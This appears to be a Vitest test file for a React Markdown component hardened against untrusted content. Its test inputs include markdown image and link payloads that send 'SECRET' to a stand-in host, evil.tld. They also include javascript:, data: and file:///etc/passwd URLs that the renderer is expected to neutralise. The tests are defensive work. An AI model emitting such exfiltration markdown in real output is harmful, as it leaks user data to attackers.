import { describe, it, expect } from "vitest";
import { render, screen } from "@testing-library/react";
import { Markdown, hiddenLinkHost, safeUrlTransform } from "./Markdown";

/** S4 (security hardening) — untrusted markdown must not fetch anything. */
describe("Markdown", () => {
  it("never renders an <img>, so an injected image URL is not fetched", () => {
    const { container } = render(
      <Markdown>{"Looks fine ![x](https://evil.tld/leak?q=SECRET) done"}</Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    const placeholder = screen.getByTestId("md-image-placeholder");
    expect(placeholder.textContent).toContain("https://evil.tld/leak?q=SECRET");
  });

  it("opens links in a new tab without opener or referrer", () => {
    render(<Markdown>{"see [docs](https://example.com/docs)"}</Markdown>);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link.getAttribute("href")).toBe("https://example.com/docs");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer nofollow");
  });

  it("names the real host after a link whose text hides it (SEC-03)", () => {
    render(<Markdown>{"see [https://github.com/a/b](https://evil.tld/x?d=SECRET)"}</Markdown>);
    const link = screen.getByRole("link", { name: "https://github.com/a/b" });
    expect(link.getAttribute("href")).toBe("https://evil.tld/x?d=SECRET");
    expect(link.getAttribute("title")).toBe("https://evil.tld/x?d=SECRET");
    expect(screen.getByTestId("md-link-host")).toHaveTextContent("evil.tld");
  });

  it("keeps a named link to GitHub as it is, with its host after it", () => {
    render(<Markdown>{"[docs](https://github.com/a/b)"}</Markdown>);
    const link = screen.getByRole("link", { name: "docs" });
    expect(link.getAttribute("href")).toBe("https://github.com/a/b");
    expect(screen.getByTestId("md-link-host")).toHaveTextContent("github.com");
  });

  it("adds nothing to a bare URL or an in-app link", () => {
    render(<Markdown>{"https://example.com/x and [home](/repos)"}</Markdown>);
    expect(screen.getByRole("link", { name: "https://example.com/x" })).toBeInTheDocument();
    expect(screen.queryByTestId("md-link-host")).toBeNull();
  });

  it("drops dangerous link schemes", () => {
    render(<Markdown>{"[a](javascript:alert(1)) [b](data:text/html,<b>x</b>) [c](vbscript:x)"}</Markdown>);
    const els = screen.queryAllByText(/^[abc]$/);
    expect(els).toHaveLength(3);
    for (const el of els) {
      expect(el.getAttribute("href")).toBeNull();
    }
  });
});

describe("safeUrlTransform", () => {
  it.each([
    ["https://example.com", "https://example.com"],
    ["http://example.com", "http://example.com"],
    ["mailto:a@b.c", "mailto:a@b.c"],
    ["/relative/path", "/relative/path"],
    ["#anchor", "#anchor"],
    ["javascript:alert(1)", ""],
    ["data:text/html,x", ""],
    ["file:///etc/passwd", ""],
  ])("%s → %s", (input, expected) => {
    expect(safeUrlTransform(input)).toBe(expected);
  });
});

describe("hiddenLinkHost", () => {
  it.each([
    ["https://evil.tld/x", "GitHub Security Advisory", "evil.tld"],
    ["https://evil.tld/x", "https://github.com/a/b", "evil.tld"],
    ["https://example.com/x", "https://example.com/x", null],
    ["https://example.com", "https://example.com/", null],
    ["/repos/1/pulls", "home", null],
    ["#top", "top", null],
    ["mailto:a@b.c", "mail us", null],
    [undefined, "nothing", null],
  ])("%s shown as %s → %s", (href, text, expected) => {
    expect(hiddenLinkHost(href, text)).toBe(expected);
  });
});
